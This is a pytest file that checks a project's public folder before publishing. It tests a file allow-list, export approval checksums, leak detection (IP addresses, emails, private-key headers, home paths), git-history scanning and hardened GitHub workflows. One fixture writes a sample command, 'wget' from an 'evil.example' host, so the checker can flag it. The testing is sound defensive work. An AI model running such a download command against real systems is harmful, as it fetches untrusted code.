"""The public file check, the public site build and the two workflows. Planted strings are cut in two, so this file passes the check itself."""
import hashlib
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

from test_site import approve, export
import build_public
import check_public as check
import export as exporter

ROOT = Path(__file__).resolve().parents[1]
FAKE = "made-up-real-value.example"
WORDS = "Approved by the owner on 24 Dec 2026. If the file changes, it needs a new approval.\n"


def put(root, name, text):
    (root / name).parent.mkdir(parents=True, exist_ok=True)
    (root / name).write_text(text, encoding="utf-8", newline="\n")


@pytest.fixture
def folder(tmp_path):
    """The smallest public folder that passes."""
    demo = json.dumps({"about": {"credit": exporter.CREDIT}, "script": "ls -la"}, ensure_ascii=False)
    put(tmp_path, "export/demo.json", demo)
    put(tmp_path, "export/approved.txt", hashlib.sha256(demo.encode()).hexdigest() + "\n" + WORDS)
    put(tmp_path, "README.md", "[Design](docs/a.md#top), [site](https://example.org) and ![logo](docs/a.svg)\n")
    put(tmp_path, "docs/a.md", "# Top\n[Back](../README.md)\n")
    put(tmp_path, "docs/a.svg", "<svg/>")
    names = [p.relative_to(tmp_path).as_posix() for p in tmp_path.rglob("*") if p.is_file()]
    put(tmp_path, "public_files.txt", "\n".join(sorted([*names, "public_files.txt"])) + "\n")
    return tmp_path


def git(root, *args):
    return subprocess.run(["git", "-c", "user.name=Test", "-c", "user.email=1+test@users.noreply.github.com", "-c", "core.autocrlf=false",
                           "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", *args],
                          cwd=root, check=True, capture_output=True, text=True).stdout


def test_a_clean_folder_passes(folder):
    assert check.problems(folder) == []


@pytest.mark.parametrize("name", ["notes.txt", "data/export.csv", "docs/new.py", ".env", ".github/workflows/new.yml"])
def test_a_file_that_is_not_on_the_list_fails(folder, name):
    put(folder, name, "x")
    assert check.problems(folder) == [f"{name}: not on the list"]


def test_a_missing_file_fails(folder):
    (folder / "docs/a.svg").unlink()
    assert "docs/a.svg: on the list, but missing" in check.problems(folder)


def test_a_file_that_git_tracks_in_a_skipped_folder_fails(folder):
    put(folder, "_site/index.html", "x")
    assert check.problems(folder) == []
    git(folder, "init", "-q")
    git(folder, "add", "-f", "_site/index.html")
    assert check.problems(folder) == ["_site/index.html: not on the list"]


@pytest.mark.parametrize("link", ["[a](docs/plan.txt)", '<img src="docs/b.svg">', '<source srcset="docs/b.svg">', "[a]: docs/plan.txt", "[a](../outside.txt)",
                                  "[a](https://github.com/Sangamesh-dev/threatloom/blob/main/docs/plan.txt)", "See PLAN" + ".md.", "It is in docs" + "/plans."])
def test_a_link_to_a_file_that_is_not_on_the_list_fails(folder, link):
    put(folder, "docs/a.md", f"# Top\n{link}\n")
    assert [p.split(":")[0] for p in check.problems(folder)] == ["docs/a.md"]


def test_a_changed_export_fails(folder):
    put(folder, "export/demo.json", (folder / "export/demo.json").read_text(encoding="utf-8").replace("-la", "-l"))
    assert check.problems(folder) == ["export/demo.json: not the approved file"]


@pytest.mark.parametrize("words", ["", "Approved.\n", WORDS + "By a person at home.\n", WORDS.replace("24 Dec", "some day in")])
def test_the_approval_holds_only_the_checksum_the_date_and_the_wording(folder, words):
    put(folder, "export/approved.txt", (folder / "export/approved.txt").read_text().split("\n")[0] + "\n" + words)
    assert check.problems(folder) == ["export/approved.txt: holds something other than the checksum, the date and the approval wording"]


@pytest.mark.parametrize("leak", ["45.67.8" + "9.10", "2a01-4f8-c0c--1".replace("-", ":"), "someone@" + "mail.example", "-----BEG" + "IN OPENSSH PRIVATE KEY-----", "ssh-rsa AAAAB3Nz" + "aC1yc2EAAAADAQAB",
                                  "0123456789abcdef" * 2 + "0123", "D:" + "\\Projects\\x", "c:" + "/Us" + "ers/x", "bad[" + ".]example", "/home/" + "someone/x"])
@pytest.mark.parametrize("name", ["README.md", "docs/a.svg"])
def test_a_leak_pattern_fails_and_the_value_is_not_repeated(folder, name, leak):
    put(folder, name, f"text {leak} text\n")
    found = check.problems(folder)
    assert found and all(p.startswith(f"{name}: ") for p in found) and leak not in "".join(found)


def test_the_export_gets_all_nine_patterns(folder):
    demo = json.dumps({"script": "wget http:" + "//evil.example/x"})
    put(folder, "export/demo.json", demo)
    put(folder, "export/approved.txt", hashlib.sha256(demo.encode()).hexdigest() + "\n" + WORDS)
    assert check.problems(folder) == ["export/demo.json: URL, domain or file name"]


def test_a_real_value_fails_and_is_never_repeated(folder):
    put(folder, "docs/a.svg", f"<svg>{FAKE.upper()}</svg>")
    found = check.problems(folder, {FAKE})
    assert found == ["docs/a.svg: real artefact value or log file name"]


def test_a_real_value_in_a_file_name_fails(folder):
    put(folder, FAKE, "x")
    found = check.problems(folder, {FAKE})
    assert "real artefact value or log file name" in "".join(found) and FAKE not in "".join(found)


def test_only_the_published_name_of_the_dataset_is_let_through(folder):
    put(folder, "docs/a.svg", "data_all.zip")
    assert check.problems(folder, {"data_all.zip"}) == []


def test_history_finds_what_a_later_commit_took_away(folder):
    git(folder, "init", "-q")
    git(folder, "add", "-A")
    git(folder, "commit", "-qm", "first")
    assert check.history(folder, {FAKE}) == []
    put(folder, "docs/plan.txt", FAKE)
    git(folder, "add", "-A")
    git(folder, "commit", "-qm", "second")
    git(folder, "rm", "-q", "docs/plan.txt")
    git(folder, "commit", "-qm", "third")
    assert check.problems(folder, {FAKE}) == []
    found = "\n".join(check.history(folder, {FAKE}))
    assert "docs/plan.txt: not on the list" in found and "real artefact value or log file name" in found and FAKE not in found


def test_history_finds_a_personal_email_and_a_value_in_a_message(folder):
    git(folder, "init", "-q")
    git(folder, "add", "-A")
    git(folder, "-c", "user.email=someone@" + "mail.example", "commit", "-qm", FAKE)
    found = "\n".join(check.history(folder, {FAKE}))
    assert "email or login" in found and "real artefact value or log file name" in found and "mail.example" not in found


SIGNATURE = "-----BEG" + "IN {0} SIGNATURE-----\n \n " + ("wsFcBAABCAAQBQJn/AA" + "AAC3NzaC1lZDI1NTE5+0123456789" + "0123456789\n ") * 3 + "=x1Yz\n -----END {0} SIGNATURE-----"
KEY = "-----BEG" + "IN OPENSSH PRIVATE KEY-----"


def signed(folder, signature, message="Update README\n"):
    """A commit as GitHub's website makes it: GitHub is the committer, and the signature is in the header."""
    git(folder, "init", "-q")
    git(folder, "add", "-A")
    who = "1+test@users.noreply.github.com> 1766600000 +0000"
    text = f"tree {git(folder, 'write-tree')}author Test <{who}\ncommitter GitHub <noreply@" + f"github.com> 1766600000 +0000\ngpgsig {signature}\n \n\n{message}"
    key = subprocess.run(["git", "hash-object", "-t", "commit", "-w", "--stdin"], cwd=folder, input=text.encode(), check=True, capture_output=True).stdout
    git(folder, "update-ref", "refs/heads/main", key.decode().strip())


@pytest.mark.parametrize("kind", ["PGP", "SSH"])
def test_a_signed_commit_from_the_website_passes(folder, kind):
    signed(folder, SIGNATURE.format(kind))
    assert check.history(folder, {FAKE}) == []
    assert check.unsigned(check.git(folder, "cat-file", "commit", "main")).endswith(b" +0000\n\nUpdate README\n")


@pytest.mark.parametrize("place", ["message", "signature", "inside the signature", "file"])
def test_a_key_anywhere_else_in_a_signed_commit_is_still_found(folder, place):
    good = SIGNATURE.format("PGP")
    if place == "file":
        put(folder, "docs/a.md", f"# Top\n{KEY}\n")
    signed(folder, {"signature": KEY + "\n abcd", "inside the signature": good.replace("=x1Yz", KEY)}.get(place, good), KEY if place == "message" else "Update\n")
    found = check.history(folder, {FAKE})
    assert len(found) == 1 and "private key" in found[0] and found[0].startswith("docs/a.md" if place == "file" else "commit ")


def test_a_signature_pasted_into_a_message_is_not_ignored(folder):
    signed(folder, SIGNATURE.format("PGP"), "gpgsig " + SIGNATURE.format("PGP") + "\n")
    assert len(check.history(folder, {FAKE})) == 1


def test_our_git_helper_never_signs(folder, monkeypatch):
    for n, (name, value) in enumerate({"commit.gpgsign": "true", "tag.gpgsign": "true", "gpg.program": "no-such-program"}.items()):
        monkeypatch.setenv(f"GIT_CONFIG_KEY_{n}", name)
        monkeypatch.setenv(f"GIT_CONFIG_VALUE_{n}", value)
    monkeypatch.setenv("GIT_CONFIG_COUNT", "3")
    git(folder, "init", "-q")
    git(folder, "add", "-A")
    git(folder, "commit", "-qm", "first")
    assert "gpgsig" not in git(folder, "cat-file", "commit", "HEAD")


def test_the_command_fails_on_a_problem_and_passes_without_one(folder, capsys):
    check.main([str(folder)])
    assert "6 files, 0 problems" in capsys.readouterr().out
    put(folder, "notes.txt", "x")
    with pytest.raises(SystemExit) as stop:
        check.main([str(folder)])
    assert "notes.txt: not on the list" in str(stop.value)


def test_every_listed_file_is_here_and_clean():
    """This also runs in the private folder, where other files are allowed to exist."""
    assert check.inside(ROOT, check.listed(ROOT)) == []


# The public site build

def test_the_public_build_needs_only_the_approved_export(tmp_path):
    (tmp_path / "export").mkdir()
    file = approve(tmp_path / "export", export())
    (tmp_path / "export/approved.txt").write_text(hashlib.sha256(file.read_bytes()).hexdigest() + "\n" + WORDS, encoding="ascii")
    build_public.main(tmp_path / "out", file)
    assert (tmp_path / "out/index.html").is_file() and (tmp_path / "out/style.css").is_file()


def test_the_public_build_stops_when_the_export_changed(tmp_path):
    file = approve(tmp_path, export())
    file.write_text(file.read_text(encoding="utf-8") + " ", encoding="utf-8")
    with pytest.raises(SystemExit, match="has not been approved"):
        build_public.main(tmp_path / "out", file)
    assert not (tmp_path / "out").exists()


# The workflows

FLOWS = {name: ROOT / ".github/workflows" / f"{name}.yml" for name in ("ci", "pages")}


@pytest.mark.parametrize("name", FLOWS)
def test_actions_are_pinned_and_permissions_start_at_none(name):
    text = FLOWS[name].read_text(encoding="utf-8")
    used = re.findall(r"uses: (\S+)", text)
    assert used and all(re.fullmatch(r"actions/[\w-]+@[0-9a-f]{40}", u) for u in used)
    assert re.search(r"^permissions: \{\}$", text, re.M) and "secrets." not in text and "pull_request_target" not in text
    assert text.count("actions/checkout@") == text.count("persist-credentials: false")


def test_ci_runs_everything_on_windows_and_linux_and_can_only_read():
    text = FLOWS["ci"].read_text(encoding="utf-8")
    assert "windows-latest" in text and "ubuntu-latest" in text and "fail-fast: false" in text
    assert text.index("tools/check_public.py") < text.index("python -m pytest")
    assert re.findall(r"^ +([\w-]+): (read|write)$", text, re.M) == [("contents", "read")]


def test_pages_checks_before_it_builds_and_only_the_last_job_can_publish():
    text = FLOWS["pages"].read_text(encoding="utf-8")
    build, deploy = text.split("\n  deploy:\n")
    steps = [build.index(s) for s in ("tools/check_public.py", "python -m pytest\n", "tools/build_public.py", "actions/upload-pages-artifact@")]
    assert steps == sorted(steps) and "needs: build" in deploy and "actions/deploy-pages@" in deploy
    assert re.findall(r"^ +([\w-]+): (read|write)$", build, re.M) == [("contents", "read")]
    assert re.findall(r"^ +([\w-]+): (read|write)$", deploy, re.M) == [("pages", "write"), ("id-token", "write")]
    assert "continue-on-error" not in text and "if:" not in text and "pull_request" not in text


@pytest.mark.parametrize("ci, word", [("true", "failed"), ("", "skipped")])
def test_without_a_browser_ci_fails_and_a_reader_skips(ci, word):
    code = "import sys, pytest; sys.path.insert(0, 'tests'); import chrome; chrome.find = lambda: None; pytest.main(['-q', '-x', '-p', 'no:cacheprovider', 'tests/test_browser.py'])"
    out = subprocess.run([sys.executable, "-c", code], cwd=ROOT, env={**os.environ, "CI": ci}, capture_output=True, text=True).stdout
    assert re.search(rf"\d+ (?:{word}|{word.replace('failed', 'error')})", out) and "passed" not in out
